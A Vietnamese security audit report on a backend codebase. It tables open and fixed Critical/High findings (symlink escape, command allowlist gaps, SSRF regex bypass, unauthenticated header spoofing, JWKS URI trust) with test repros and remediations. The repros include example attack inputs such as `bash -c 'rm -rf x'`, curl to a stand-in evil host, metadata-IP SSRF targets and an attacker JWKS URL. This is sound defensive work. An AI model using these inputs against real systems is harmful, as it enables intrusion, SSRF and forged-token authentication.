# SA4E-411 — Security Findings còn mở (Critical/High)

- Đối chiếu với code HEAD `901be475` (worktree `SA4E-411`), đọc trực tiếp từng file; không dựa vào trạng thái "Open" trong báo cáo cũ.
- Nguồn: SECURITY-REVIEW, SECURITY-ASSESSMENT, PENTEST-REPORT, SECURITY-DEPLOY-REVIEW, TA-REVIEW-A (worktree), TA-REVIEW-B (workspace chính; worktree chưa có file này).
- Chỉ báo finding. Không sửa code, không commit.
- Lưu ý chung: `PatchProtocol`, `StagedPatchService`, `buildArgVector` chưa có caller production (chỉ test), nên SEC-01..05 là lỗi tiềm ẩn, sẽ thành khai thác được khi nối vào agent loop.

## 1. Bảng finding còn mở

| ID | Severity | Ticket | File:line (HEAD) | Repro (test cần viết) | Remediation | Trạng thái |
|----|----------|--------|------------------|-----------------------|-------------|------------|
| SEC-01 | **Critical** | SA4E-417 | `backend/src/engine/security/patch-protocol.ts:87,93-99,129` | Tạo workspace tmp + thư mục `outside/`. `fs.symlinkSync(outside/new.txt, ws/link.txt)` (đích chưa tồn tại). `validateAndApply({filePath:'link.txt', originalContentHash: EMPTY_HASH, diff: tạo "x", expectedNewHash: sha('x')})`. Kỳ vọng: `SYMLINK_ESCAPE_FORBIDDEN`. Hiện tại: `existsSync` = false, nhánh creation chỉ kiểm thư mục cha, `writeContent` theo symlink và tạo `outside/new.txt`. Thêm biến thể: symlink trỏ vào thư mục không tồn tại, symlink vòng. | Dùng `fs.lstatSync(directAbs)` thay `existsSync`; nếu là symlink thì `realpath` (hoặc từ chối) và kiểm chứa trong workspace. Khi ghi: mở bằng `O_NOFOLLOW`/`O_EXCL` cho creation, ghi qua tmp + rename trong thư mục cha đã resolve. | OPEN (xác nhận) |
| SEC-02 | **High** | SA4E-424 | `backend/src/engine/security/staged-patch.ts:100-119` | Stage patch A (hash khác patch B). Duyệt approval của A (`decision='APPROVED'`). Gọi `applyAfterApproval(run, proj, recordA, patchB)`. Kỳ vọng: `PATCH_MISMATCH`. Hiện tại: B được ghi. Thêm test: ghép `record.changeSetId` của X với `approvalId` APPROVED của Y; `agent_run_id` khác. | Lưu `diff_hash`/`file_path`/`expected_new_hash` (hoặc diff) vào `change_set` lúc `stage`. `applyAfterApproval(changeSetId, approvalId)` đọc lại từ DB. Kiểm `approval.proposed_changeset_id == changeSetId` và `agent_run_id`. So sánh hash patch với bản đã stage. | OPEN (xác nhận) |
| SEC-03 | **High** | SA4E-424 | `staged-patch.ts:74-90` (stage), `:126-127` (UPDATE không transaction) | Stage patch invalid (`STALE_BASE`). Kỳ vọng: không có `approval_request` PENDING, hoặc approval bị chặn. Hiện tại: vẫn INSERT approval PENDING, người duyệt bấm APPROVED rồi apply mới bị từ chối. Test fault-injection: lỗi giữa INSERT thứ hai và thứ ba, kỳ vọng không còn change_set mồ côi. | Chỉ tạo approval khi `probe.applied`. Bọc 3 INSERT và UPDATE `APPLIED` + execution_run trong một transaction (không try/catch nuốt lỗi trong tx). | OPEN (xác nhận) |
| SEC-04 | **High** | SA4E-417 | `backend/src/engine/security/sandbox.ts:62-77` | `buildArgVector('bash', ['-c','rm -rf x'])`, `buildArgVector('curl', ['http://evil/x','-o','y'])`, `buildArgVector('node', ['--eval','...'])`. Kỳ vọng: `EXECUTABLE_NOT_ALLOWED`. Hiện tại: cả ba đi qua (không có ký tự trong `SHELL_METACHARS`). | Thêm `ALLOWED_EXECUTABLES` (npm, node, python, mvn, gradle, git…) so khớp basename, chặn đường dẫn tuyệt đối/tương đối trong `executable`. Chặn subcommand/flag nguy hiểm (`-c`, `--eval`, `-e`) theo từng executable. Ưu tiên nhận lệnh từ danh mục khai báo sẵn. | OPEN (xác nhận) |
| SEC-05 | **High** | SA4E-417 / SA4E-420 | `backend/src/engine/security/tool-schemas.ts:115-120` (`continue` trước `:127`) | `validateToolArgs('get_file_skeleton', {file_path:'src/a.ts'})`: kỳ vọng `valid && sanitized.file_path === 'src/a.ts'`. Hiện tại `valid=true` nhưng `sanitized` rỗng. Test thứ hai: `query: "foo(bar)"` và `"a[0]"` (free-text hợp lệ) bị `SHELL_METACHARS` chặn nhầm. Test thứ ba: `file_path` chứa `\0`, đường dẫn Windows `C:\x` (hiện bị chặn bởi `\\` trước khi vào nhánh path). | Gán `sanitized[field.name] = normalizedPath` trước `continue`. Chỉ áp `SHELL_METACHARS` cho semantic `identifier`/path/exec arg, không áp cho `free-text` (không có shell). Thêm kiểm NUL. `core-tools.ts:101,132` dùng `fp` gốc, phải chuyển sang dùng `v.sanitized`. | OPEN (xác nhận) |
| SEC-06 | **High** | SA4E-420 | `backend/src/engine/agent-tools/workspace-source-loader.ts:11-17` | Trong workspace tạo symlink `ws/leak.txt` trỏ tới file ngoài workspace. `loader('leak.txt')`. Kỳ vọng: `PATH_OUTSIDE_WORKSPACE`. Hiện tại: kiểm tra chỉ là `path.resolve` + `startsWith` (lexical), `readFile` đi theo symlink và trả nội dung ngoài. Thêm test: `read_code_block` đọc file không thuộc snapshot / hash khác `content_hash`. | Dùng `resolveContainedPath`/`resolveWorkspacePath` (đã có trong `sandbox.ts`) rồi `realpath` trước khi đọc. Đọc nội dung theo snapshot đã pin (so `content_hash`), không đọc working tree. | OPEN (mới phát hiện, TA chỉ nêu phần working tree) |
| SEC-07 | **High** | SA4E-416 | `backend/src/engine/agent/agent-persistence.ts:182-188` | Tạo approval, `decideApproval(id,run,proj,'APPROVED','u1')` rồi `decideApproval(id,run,proj,'REJECTED','u2')`. Kỳ vọng: lần hai throw `APPROVAL_ALREADY_DECIDED`. Hiện tại: ghi đè và phát `APPROVAL_DECIDED`. Test: id không tồn tại (không được phát event); `runId` không khớp. | `UPDATE … WHERE id=? AND agent_run_id=? AND project_id=? AND decision='PENDING'`; kiểm số dòng đổi, nếu 0 thì throw. Ghi event cùng transaction. Thêm trigger SQL chặn UPDATE khi `decision <> 'PENDING'`. | OPEN (xác nhận) |
| SEC-08 | **High** | SA4E-423 | `backend/src/engine/agent/agent-state-recovery.ts:117` (và `:38` thứ tự plan) | Tạo plan v1 `APPROVED`, plan v2 `DRAFT`/`REJECTED`. `summarizeForResume`: kỳ vọng `approvedPlan` = v1. Hiện tại lấy v2 (plan cuối theo version). Thêm test: nhiều pending approval, step `SKIPPED`/`FAILED`, hai run ghi xen kẽ (liên tục theo `id`). | Lọc plan `status IN ('APPROVED','EXECUTING')`, lọc step theo `plan_id`. Contiguity theo `seq` riêng từng run thay vì id toàn cục. Đồng bộ chữ ký với TDD §4.7 hoặc cập nhật TDD. | OPEN (xác nhận) |
| SEC-09 | **High** | SA4E-413 / SA4E-414 | `backend/src/engine/db/migration-v6.ts` (18 trigger, toàn bộ `trg_16k_*`), `backend/src/engine/pipeline/index-pipeline.ts:52,65` | Test: `UPDATE index_snapshot SET status='BUILDING' WHERE status='READY'` phải bị chặn. Ghi artifact (symbol, relation, chunk) vào snapshot `READY` phải bị chặn. Trigger FK-ngữ-nghĩa mới có cho `sym/occ/rel/chunk/evidence/chat_pin`. Thiếu trigger cho các bảng còn lại (TA: 7/≥12, HEAD có 18 trigger nhưng chưa có trigger bất biến snapshot). Pipeline: handler J tùy chỉnh để snapshot ở `BUILDING` vẫn được xem là hoàn tất. | Thêm trigger `BEFORE UPDATE OF status` chặn `READY → *` (chỉ cho `READY → SUPERSEDED`) và `BEFORE INSERT/UPDATE/DELETE` trên bảng artifact khi snapshot không `BUILDING`. Chỉ orchestrator được flip trạng thái; fail nếu J ngoài orchestrator. Thêm migration V7, không sửa V6 tại chỗ. | OPEN (cần xác nhận lại sau khi đọc migration-v6 đầy đủ; mức độ giữ theo TA-A) |
| SEC-10 | **High** | SA4E-425 | `backend/src/engine/agent/sse-stream.ts:67-70`, `agent-event-log.ts:60-63` | Hai project P1/P2, mỗi project một run. `transport.replay(runP1.id)` bằng ngữ cảnh P2. Kỳ vọng: từ chối. Hiện tại `replay(runId)`/`log.replay` chỉ lọc `agent_run_id`, không có `project_id`, nên ai biết runId đọc được toàn bộ event (payload gồm approval, tool args). Thêm test `type` chứa `\n` để kiểm tra SSE frame injection (`formatSseFrame:41`). | Thêm tham số `projectId` (từ principal đã xác thực) vào `replay`/`publish`, `WHERE agent_run_id=? AND project_id=?`. Route SSE phải kiểm run thuộc project của principal. Làm sạch `type` theo allowlist. | OPEN (mới, tiềm ẩn đến khi có route) |
| SEC-11 | **High** | SA4E-429 | `backend/src/config/EntraConfig/env-parse.ts:27-31,39-41`, `schema.ts:44-49` | Chưa có security review cho thay đổi auth config. Test cần có: `ENTRA_AUTHORITY=http://…` → reject; `ENTRA_ISSUER` đặt khác tenant-derived → reject (BR-04); `ENTRA_AUTHORITY="  "` → derive từ tenant, không ghi đè bằng chuỗi rỗng; `ENTRA_JWKS_URI=https://evil.example/keys` (https hợp lệ nhưng khác host `login.microsoftonline.com`) → reject hoặc cảnh báo; `redirectUri` `http://localhost` chỉ khi non-prod. Code hiện tại đã `httpsUrl.optional()` (không còn bypass `''`), nhưng chưa thấy kiểm host của `jwksUri`/`issuer` theo tenant. | Mở ticket riêng + security review (security-agent). Ràng buộc `authority/issuer/jwksUri` thuộc `login.microsoftonline.com/{tenant}` (allowlist host). Cấm `http://` redirect ngoài loopback ở production. Thêm test hồi quy cho regression df1a4f12. | OPEN (chờ review; không tìm thấy lỗ hổng khai thác trực tiếp trong code hiện tại) |
| SEC-12 | **High** | Chưa có ticket (SA4E-426 liên quan) | `backend/src/server/routes/tools.ts:59-71` | Gọi `POST /mcp/tools/call` không có Authorization, header `X-User-Id: admin`, `X-Project-Id: <project khác>`, khi `CODE_INTEL_API_KEY` chưa đặt. Kỳ vọng: 401. Hiện tại: `args.__userId='admin'` (chỉ log warn), `__projectId`/`__workspaceRoot` lấy thẳng từ header (`:96-106`). Đây là PENT-03 còn lại sau bản sửa `stripReservedKeys`. | Fail-closed khi không có principal xác thực: bỏ nhánh `X-User-Id`. Bắt buộc API key/JWT ở mọi môi trường không phải dev tường minh (`NODE_ENV!=='development'`). Ràng buộc `X-Workspace-Root` với `MCP_WORKSPACE_ROOTS`. Thực thi SEC-03 TODO (grant per-tenant). | OPEN (xác nhận, giảm mức so với báo cáo cũ) |
| SEC-13 | **High** | Chưa có ticket | `backend/src/server/routes/database.ts:30-36,52-74,76-96` | (a) User có session hợp lệ nhưng không có `CONFIG_EDIT` gọi `POST /api/admin/database/test-connection` với `host: '169.254.169.254'`, `127.0.0.1`, `10.0.0.5`. Kỳ vọng: 403/400. Hiện tại: chỉ `validateSession`, không kiểm quyền (đầu file ghi "CONFIG_EDIT" nhưng không thực thi) và `host` không bị lọc. Phản hồi còn phân biệt `AUTH_FAILED`/`CONN_TIMEOUT` (port-scan oracle). (b) `/migrate` cùng thiếu quyền, mở kết nối `source` trước khi vào SSE. | Dùng `ctx.requireAuth` + `requirePermission('CONFIG_EDIT')` như `config-llm.ts`. Validate `host` bằng `validateExternalUrl`-tương đương (chặn loopback, link-local, RFC1918 trừ allowlist cấu hình). Trả lỗi chung. Giới hạn tần suất. | OPEN (Critical cũ đã hạ: auth đã thêm, còn thiếu authz + SSRF) |
| SEC-14 | **High** | Chưa có ticket | `backend/src/server/routes/admin/config-llm.ts:74-78` | Cấu hình `llm.baseUrl = 'http://localhost.evil.com:80'` hoặc `'http://127.0.0.1.evil.com'`, gọi `POST /api/admin/llm/test`. Kỳ vọng: `SSRF blocked`. Hiện tại: regex `/^https?:\/\/(localhost\|127\.0\.0\.1)(:\d+)?/i` không có neo cuối, nên host giả mạo được xem là local và bỏ qua `validateExternalUrl`. | Parse bằng `new URL`, so sánh `hostname === 'localhost' \|\| '127.0.0.1' \|\| '::1'` tuyệt đối. Resolve DNS và chặn IP nội bộ sau khi resolve (chống rebinding). | OPEN (mới, bypass SSRF còn trong code đã "sửa") |
| SEC-15 | **High** | Chưa có ticket | `backend/docker-compose.yml:26-31,38-50` | Test cấu hình (`docker compose config` + kiểm tra YAML trong CI): service không có `deploy.resources.limits`/`mem_limit`; Postgres publish `5432:5432` ra mọi interface; `POSTGRES_PASSWORD` truyền qua env (`docker inspect` thấy). Kỳ vọng: không có `ports` cho postgres, có limits, dùng `*_FILE` secret. | `127.0.0.1:5432` hoặc bỏ `ports`, network `internal: true`. Thêm `mem_limit/cpus/pids_limit`. Dùng Docker secrets (`POSTGRES_PASSWORD_FILE`). Thêm `cap_drop: [ALL]`, `security_opt: [no-new-privileges:true]`. | OPEN (SECURITY-DEPLOY-REVIEW: Critical/High chưa xử lý) |

Tổng: **1 Critical, 14 High còn mở** (đã dedup theo gốc vấn đề).

## 2. Đã xác nhận ĐÃ FIX tại HEAD (không còn mở)

| Báo cáo cũ | Bằng chứng ở HEAD |
|-----------|-------------------|
| F-01/PENT-01 DB endpoints không auth | `database.ts:43,53,77,99` có `requireDatabaseAuth` (còn thiếu authz: SEC-13) |
| F-06..08/PENT-02 `/api/index/*` không auth | `api-index.ts:34,49,54,61,66,72` + `HttpRouteRegistrar.ts:84` `jwtAuth` |
| F-13/PENT-04 token XSS | `admin/static.ts:26` allowlist ký tự trước khi chèn |
| F-15/PENT-05 thiếu quyền LLM test | `config-llm.ts:63` `CONFIG_EDIT` (còn bypass regex: SEC-14) |
| PENT-06 liệt kê tool không auth | `tools.ts:113-115` yêu cầu caller |
| PENT-09 graph sync dưới quyền đọc | `kb-graph.ts:90` `RBAC_MANAGE` |
| I-03 `allowInsecureRemote` | Mặc định `false`, risk accepted trong SECURITY-DEPLOY-REVIEW |

## 3. Mapping theo ticket con

| Ticket | Finding |
|--------|---------|
| SA4E-413 Migration V6 | SEC-09 |
| SA4E-414 Snapshot pipeline | SEC-09 |
| SA4E-415 Retrieval | Không có finding Critical/High (xem ghi chú) |
| SA4E-416 Agent persistence | SEC-07 |
| SA4E-417 Patch/sandbox/schemas | SEC-01, SEC-04, SEC-05 |
| SA4E-418 Repo map | Không có |
| SA4E-419 AST chunking | TA-A nêu re-embed không transaction (tính toàn vẹn, High nhưng không phải bảo mật), ghi chú cuối |
| SA4E-420 Core tools | SEC-05 (phần dùng `v.sanitized`), SEC-06 |
| SA4E-421..422 Scratchpad/tokenizer | Không có |
| SA4E-423 State recovery | SEC-08 |
| SA4E-424 Staged patch | SEC-02, SEC-03 |
| SA4E-425 SSE | SEC-10 |
| SA4E-426 API pinned snapshot | SEC-12 (liên quan; gốc nằm ở `tools.ts`) |
| SA4E-427/428 Test | Không có (cần test mới cho các SEC ở trên) |
| SA4E-429 Regression + EntraConfig | SEC-11 |
| Chưa có ticket (Epic-level, hạ tầng cũ) | SEC-12..15, cần tạo ticket con mới hoặc chuyển backlog SA4E-438 |

## 4. Ghi chú và giới hạn

- Chưa chạy bất kỳ test hay exploit nào. Cột "Repro" là test cần viết; kết quả "hiện tại" là suy ra từ đọc code, riêng SEC-01 và SEC-05 phép suy luận rất rõ (nhánh `existsSync`, `continue`).
- SEC-09: đã đếm 18 trigger `trg_16k_*` nhưng chưa đọc toàn bộ SQL để kết luận bảng nào thiếu. Cần xác nhận khi viết test.
- SEC-15: chỉ kiểm `backend/docker-compose.yml` (prod). Các file `*.dev/test/local-kb` có mật khẩu mặc định, chấp nhận cho dev.
- SEC-11: tôi không tìm thấy bypass trong `schema.ts`/`env-parse.ts`; mức High giữ vì thay đổi auth config chưa có security review theo TA-B §12.
- Chưa đưa vào bảng (Medium theo báo cáo cũ, chưa kiểm lại): HSTS thiếu (`security-headers.ts` không có `Strict-Transport-Security`), CSP `unsafe-inline/unsafe-eval` (`:27`), `/api/dashboard|kb/graph|analytics` trong `routes/api.ts` không thấy auth middleware, chính sách mật khẩu 6 ký tự.
- Tính toàn vẹn không phải bảo mật, cần ticket: SA4E-419 re-embed không transaction và UNIQUE chặn retry; SA4E-413 sửa V6 tại chỗ.
- TA-REVIEW-A chỉ có ở worktree, TA-REVIEW-B chỉ có ở workspace chính (`c:/projects/kiro/SDLC-Agents-4-Enterprise`).


---

## 5. Re-verification vòng 1 trên main

- Ngày: 2026-11-16. Reviewer: security-agent. Worktree: `c:\projects\kiro\SDLC-Agents-4-Enterprise`, branch `main` HEAD `ab6594d8` + working tree (không dùng worktree SA4E-411). Baseline đối chiếu: `901be475` (mục 1).
- Phương pháp: đọc code hiện tại từng finding, rồi chạy lại test. Không sửa code, không commit.
- Test đã chạy (read-only): `vitest run src/engine/security src/engine/agent src/engine/agent-tools src/engine/db/__tests__/migration-v7.test.ts src/engine/pipeline src/config` = 25 file, 186 pass, 2 skipped. `vitest run entra` = 8 file, 55 pass. Hai test bị skip là `security-fix2.test.ts:49` và `:67` (symlink file cần quyền trên Windows). Biến thể junction `:58` chạy và pass. Cần chạy lại trên Linux/CI để có bằng chứng symlink thật.
- `backend/src/server`, `backend/docker-compose.yml`, `config-llm.ts`, `database.ts`, `tools.ts` **không thay đổi** giữa `901be475` và `ab6594d8` (`git diff --stat` rỗng), nên SEC-12..15 giữ nguyên.
- **Pentest động: chưa thực hiện.** `.code-intel/settings.json` trỏ `127.0.0.1:9183` (pid 3464, Kiro), `/health` trả `{"status":"ok","mode":"wrapper"}`. Đó là wrapper của IDE, không có `/version` hay commit, không chứng minh được rằng nó chứa các route `/api/admin/database`, `/mcp/tools/call`. Không thể kết luận fresh theo `ug-evidence.md`, và không bắn payload khai thác vào instance của user. Các finding route dưới đây dựa trên đọc code.

### 5.1 Trạng thái SEC-01..15 trên main

| ID | Sev baseline | Trạng thái | Bằng chứng (file:line) | Test chứng minh | Còn lại / ghi chú |
|----|-------------|-----------|------------------------|-----------------|-------------------|
| SEC-01 | Critical | **FIXED** | `security/patch-protocol.ts:70-91` (`entryExists` dùng `lstatSync`, entry tồn tại kể cả symlink dangling đi qua `resolveWorkspacePath`), `:108`; `security/sandbox.ts:43-51`; `indexer/path-safety.ts:52-74` (realpath lỗi trả null thành `SYMLINK_ESCAPE_FORBIDDEN`) | `security-fix2.test.ts:49` (dangling symlink), `:58` (junction, PASS), `:67` (loop), `:73` (tạo file hợp lệ) | `:49`, `:67` skipped trên Windows. Residual Medium: TOCTOU giữa resolve và `writeContent` (TA-REREVIEW-2 N3), không dùng `O_NOFOLLOW`. |
| SEC-02 | High | **FIXED** | `security/staged-patch.ts:88-100` (đọc patch từ bảng `staged_patch`, kiểm `diff_hash`), `:113-123` (approval phải cùng project, run, `proposed_changeset_id`); `db/migration-v8.ts:39-53` (trigger chặn UPDATE staged_patch) | `staged-patch-fix2.test.ts:63`, `:78`, `:91` | Residual Low: không có claim nguyên tử khi hai lần `applyAfterApproval` song song (lần hai bị `STALE_BASE` vì hash đổi). `staged_patch` chưa có trigger chặn DELETE. |
| SEC-03 | High | **FIXED** | `staged-patch.ts:68-85` (stage trong `withTransaction`, invalid patch chỉ tạo change_set `DISCARDED`, `approvalId=null`), `:137-140` (flip APPLIED + execution_run cùng transaction) | `staged-patch-fix2.test.ts:102`, `:109`, `:130` | Không còn. |
| SEC-04 | High | **FIXED** (có residual) | `security/sandbox.ts:66-95` (allowlist `npm,node,python,python3,mvn,gradle,git`, chặn path, `FORBIDDEN_ARGS`), `:97-109` | `security-fix2.test.ts:80-103` (EXECUTABLE_NOT_ALLOWED, DANGEROUS_ARG_FORBIDDEN) | Residual Medium: `FORBIDDEN_ARGS` là denylist. `mvn`/`gradle` không có flag nào bị chặn (init script, plugin exec); `node --import/--loader/--experimental-loader` không bị chặn; `npm run/install` và `python script.py` chạy mã trong workspace. Chấp nhận nếu runner luôn nằm trong container rootless (TA-REREVIEW-2 N4); phải ghi vào TDD. |
| SEC-05 | High | **FIXED** | `security/tool-schemas.ts:106-111` (free-text dùng `FREE_TEXT_META`), `:127-152`; `agent-tools/core-tools.ts:70,106` dùng `v.sanitized.file_path` | `security-fix2.test.ts:114`, `:122`, `:128`, `:136`; `core-tools-fix2.test.ts:38` | Residual Low: `tool-schemas.ts:147` `Boolean(raw)` làm chuỗi `"false"` thành `true`. `core-tools.ts:102` kiểm giới hạn dòng bằng `start/end` thô, chưa dùng giá trị sanitized. |
| SEC-06 | High | **FIXED** (symlink) | `agent-tools/workspace-source-loader.ts:10-21` dùng `resolveWorkspacePath` (realpath) | `core-tools-fix2.test.ts:69`, `:73` (junction ra ngoài bị từ chối), `:78` | Residual Medium (R-420-a, TA chấp nhận): `core-tools.ts:106` đọc working tree, không so `content_hash` của snapshot đã pin, nên nội dung có thể lệch snapshot. Cần ticket tính toàn vẹn. |
| SEC-07 | High | **FIXED** | `agent/agent-persistence.ts:211-221` (`guardedUpdate` từ `PENDING`, khớp `runId`+`projectId`, ghi event cùng transaction); `agent/agent-state-guard.ts:54`; `db/migration-v7-triggers.ts:117-119` (trigger `approval_final`) | `agent-persistence.fix.test.ts:40` (không ghi đè), `:49`, `:55`; `migration-v7.test.ts:141` | Không còn (SQLite). |
| SEC-08 | High | **FIXED** | `agent/agent-state-recovery.ts:108-150` (chỉ plan `APPROVED/EXECUTING`, lọc step theo `plan_id`, SKIPPED hoàn tất, dependency), `:52,81` dùng `run_seq` | `agent-fix2.test.ts:59`, `:136`, `:148`, `:156`, `:173`, `:184` | Không còn. |
| SEC-09 | High | **FIXED** (SQLite) | `db/migration-v7-triggers.ts:88-114` (READY chỉ sang SUPERSEDED; 7 bảng artifact bị khóa INSERT/UPDATE/DELETE khi snapshot `READY/SUPERSEDED`); `pipeline/index-pipeline.ts:192-217` (flip `BUILDING`→`READY/FAILED` bằng một UPDATE có điều kiện, J custom FAILED thì snapshot FAILED) | `migration-v7.test.ts:157`, `:165`, `:173`, `:183`, `:190`; `index-pipeline.publish.test.ts:19-50` | Residual Medium: chưa có `migration-v7-pg` (TA-REREVIEW-2 N1). Nếu bật PostgreSQL cho engine, SEC-07 và SEC-09 sẽ không còn trigger. Cần ticket trước khi bật PG. |
| SEC-10 | High | **FIXED** (tầng engine) | `agent/sse-stream.ts:59-64,80-82,92-97,112-114` (`SSE_EVENT_TYPE` allowlist, `assertRunVisible` theo `project_id`, replay cần `projectId`) | `agent-fix2.test.ts:113` (run của project khác), `:121` (newline trong type) | Residual Low: `AgentEventLog.replay` (`agent-event-log.ts:72`) vẫn nhận `projectId` tùy chọn. Chưa có route HTTP nên chưa chứng minh được `projectId` lấy từ principal đã xác thực (R-425-a). Phải kiểm lại khi route ra đời. |
| SEC-11 | High | **PARTIAL** | Xem 5.2 | `config/EntraConfig/__tests__/entra-config-hosts.test.ts:29-109` (untracked) PASS | Còn 3 lỗ hổng, và thay đổi chưa commit. |
| SEC-12 | High | **OPEN** | `server/routes/tools.ts:59-71` (nhánh `X-User-Id` chưa xác thực), `:96-106` (`X-Project-Id`, `X-Workspace-Root` lấy thẳng từ header), `:158-199` (không 401 khi không có principal). `HttpRouteRegistrar.ts:86` `apiKeyAuth` là no-op khi `CODE_INTEL_API_KEY` trống (`api-key-auth.ts:49-53`); `docker-compose.yml:12-20` không đặt `CODE_INTEL_API_KEY` hay `CODE_INTEL_REQUIRE_AUTH`, `.env.example:51` mặc định `false` | Không có test cho nhánh này | Mặc định production là anonymous. Cần fail-closed. Xem 5.3. |
| SEC-13 | High | **OPEN** | `server/routes/database.ts:30-36` (chỉ `validateSession`, không `CONFIG_EDIT` dù header `:4` ghi vậy), `:52-74` (host không lọc, trả `msg` thô và code phân biệt AUTH/TIMEOUT), `:76-96` (`/migrate` mở kết nối source ngoài try, không authz), `:105` (`switch-to-sqlite` cũng thiếu authz) | Không có test | Auth đã thêm, authz và SSRF còn thiếu. |
| SEC-14 | High | **OPEN** | `server/routes/admin/config-llm.ts:74-78` regex `/^https?:\/\/(localhost\|127\.0\.0\.1)(:\d+)?/i` không neo cuối; `localhost.evil.com` và `127.0.0.1.evil.com` bypass `validateExternalUrl` | Không có test | Permission `CONFIG_EDIT` đã có (`:63`), bypass SSRF còn. |
| SEC-15 | High (deploy Critical) | **OPEN** | `backend/docker-compose.yml:42-43` (`5432:5432` ra mọi interface), `:17,40` (`POSTGRES_PASSWORD` qua env), không có `mem_limit/cpus/pids_limit`, `cap_drop`, `no-new-privileges`, network `internal` | Không có test | Xem SECURITY-DEPLOY-REVIEW. |

Tổng trên main: **0 Critical, 5 High còn mở** (SEC-11 PARTIAL, SEC-12..15 OPEN). SEC-01..10 đã FIXED (10/15).

### 5.2 SEC-11 EntraConfig: chi tiết review

Phạm vi: `schema.ts` (đang sửa, chưa commit, +53 dòng), `__tests__/entra-config-hosts.test.ts` (untracked), `env-parse.ts` (đã commit).

| Hạng mục | Kết quả | Bằng chứng |
|---|---|---|
| Allowlist host `authority/issuer/jwksUri` | **OK** | `schema.ts:19-26,40-65`: so `url.hostname === login.microsoftonline.com` và `https:`; userinfo/suffix/prefix/trailing-dot đều bị từ chối vì dùng `URL.hostname`. Test `:50` |
| Ràng buộc tenant (authority, issuer, jwksUri) | **OK** | `:59-63` (khi `tenantId` là GUID); `common/organizations/consumers` chỉ kiểm host (test `:88`). BR-04 `:108-117` |
| jwksUri cùng host với authority | **OK** | `:61-62`. Test `:58` |
| Blank env không ghi đè bằng chuỗi rỗng; regression `df1a4f12` | **OK** | `env-parse.ts:27-31,39-41` (`optionalEnv`), `schema.ts:93-98` (`.optional()`, không `.default('')`), `applyDerivedDefaults` dùng `||` (`:133-141`). Test `:74`, `:35` |
| Loopback IdP | **OK có điều kiện** | `schema.ts:22-26` chỉ cấm khi `NODE_ENV==='production'`. Test `:97`. Rủi ro Medium: `NODE_ENV` không đặt thì coi là non-prod (fail-open). Đề xuất chỉ cho loopback khi `NODE_ENV` là `development` hoặc `test`. |
| `redirectUri` production | **OPEN (11b)** | `schema.ts:89-92` vẫn cho `http://localhost:<port>` và `127.0.0.1` ở mọi môi trường, không kiểm host. Yêu cầu "redirectUri production" chưa được đáp ứng. Test `:105` còn khóa hành vi này ("unchanged rule"). |
| Verifier đồng bộ trên đường bearer | **OPEN (11a, quan trọng nhất)** | `server/middleware/verifiers/entra-auth.ts:16-18` đọc `ENTRA_AUTHORITY`, `ENTRA_ISSUER` thẳng từ `process.env`; `:46` đọc `ENTRA_JWKS_URI` thẳng từ env, không qua `EntraConfigSchema`. `jwt-auth.ts:130` gọi `getEntraVerifier()` (bản này) cho mọi bearer token. `validateEntraAuthConfig` (`:27-32`) chỉ kiểm có/không. Kết quả: `ENTRA_JWKS_URI=https://evil.example/keys` vẫn được `EntraRS256Verifier` dùng để tải khóa, nên tokens ký bằng khóa kẻ tấn công vẫn xác thực được trên đường chính. Chỉ `getEntraVerifierAsync()` (`:58-72`, dùng `loadEntraConfigAsync`) được bảo vệ. Chưa có test cho đường này. |
| Thay đổi chưa commit | **OPEN (11c)** | `schema.ts` modified, `__tests__/` untracked. Chưa nằm trong main. Test phải vào cùng commit. |

Việc phải làm cho SEC-11: (1) sửa `getEntraVerifier()` dùng giá trị đã validate (`loadEntraConfig` đồng bộ hoặc gọi `idpEndpointViolations` trên env khi khởi động và fail-fast ở `validateEntraAuthConfig`), thêm test jwt-auth với `ENTRA_JWKS_URI` ngoài allowlist; (2) cấm `http://localhost` cho `redirectUri` khi `NODE_ENV==='production'`, đổi test `:105`; (3) loopback IdP chỉ khi `NODE_ENV` ∈ {development,test}; (4) commit `schema.ts` + test.

### 5.3 Finding Critical/High trong 4 báo cáo gốc

| Báo cáo gốc | Finding | Trạng thái trên main | Liên kết |
|---|---|---|---|
| SECURITY-REVIEW #1, PENTEST PENT-01/08, ASSESSMENT F-02/F-03/I-01 | DB admin endpoints không auth, SSRF | **PARTIAL**: `database.ts:43,53,77,99` đã có session; thiếu authz + host filter | SEC-13 |
| SECURITY-REVIEW #2, PENT-02, F-06..08 | `/api/index/*` ghi file không auth | **FIXED**: `api-index.ts:34-89` `requireAuth` mỗi handler, `HttpRouteRegistrar.ts:84`. Residual (đã risk-accept trong `api-index-auth.ts:63-67`): session principal không bind project | không ticket |
| SECURITY-REVIEW #3, PENT-03, F-10 | MCP tool call mạo danh | **PARTIAL**: `stripReservedKeys` và JWT grant có (`tools.ts:53-93`); nhánh không xác thực còn | SEC-12 |
| SECURITY-REVIEW #4, PENT-04, F-13 | Token XSS admin SPA | **FIXED**: `admin/static.ts:26` allowlist ký tự. Residual Low: token fixation qua `?token=` | không ticket |
| SECURITY-REVIEW #5, PENT-05, F-15 | SSRF LLM test | **PARTIAL**: `config-llm.ts:63` có `CONFIG_EDIT`; regex bypass | SEC-14 |
| SECURITY-REVIEW #6, PENT-07 | Webview API write không auth | **PARTIAL**: `/api/tags/*` có `apiKeyAuth` (`HttpRouteRegistrar.ts:85`) nhưng no-op khi không đặt `CODE_INTEL_API_KEY`. `/api/dashboard`, `/api/kb/graph`, `/api/analytics`, `/api/quality` (`routes/api.ts:18-86`) không có auth (read, Medium) | SEC-12 (mặc định fail-open) |
| SECURITY-REVIEW #7, PENT-06 | Liệt kê tool không auth | **FIXED**: `tools.ts:113-118` trả 401 khi không có caller | không ticket |
| SECURITY-REVIEW #8, PENT-09 | Graph sync dưới quyền đọc | **FIXED**: `admin/kb-graph.ts:86-90` `RBAC_MANAGE` | không ticket |
| SECURITY-DEPLOY-REVIEW Critical: secrets trong env, không resource limit; High: network, PG port | | **OPEN** | SEC-15 |
| SECURITY-DEPLOY-REVIEW High: log tập trung, alerting | | Accepted for MVP theo báo cáo gốc, không đổi | backlog SA4E-438 |
| SECURITY-ASSESSMENT I-03 `allowInsecureRemote` | | Accepted with controls, không đổi | không |
| TA-REREVIEW-1/2/3, TA-REVIEW-B2 | Không có finding bảo mật Critical/High mở. Blocker kỹ thuật đã Resolved. | APPROVED toàn bộ, chỉ còn nợ (R-420-a, N1 PG, N4 denylist) | xem 5.4 |

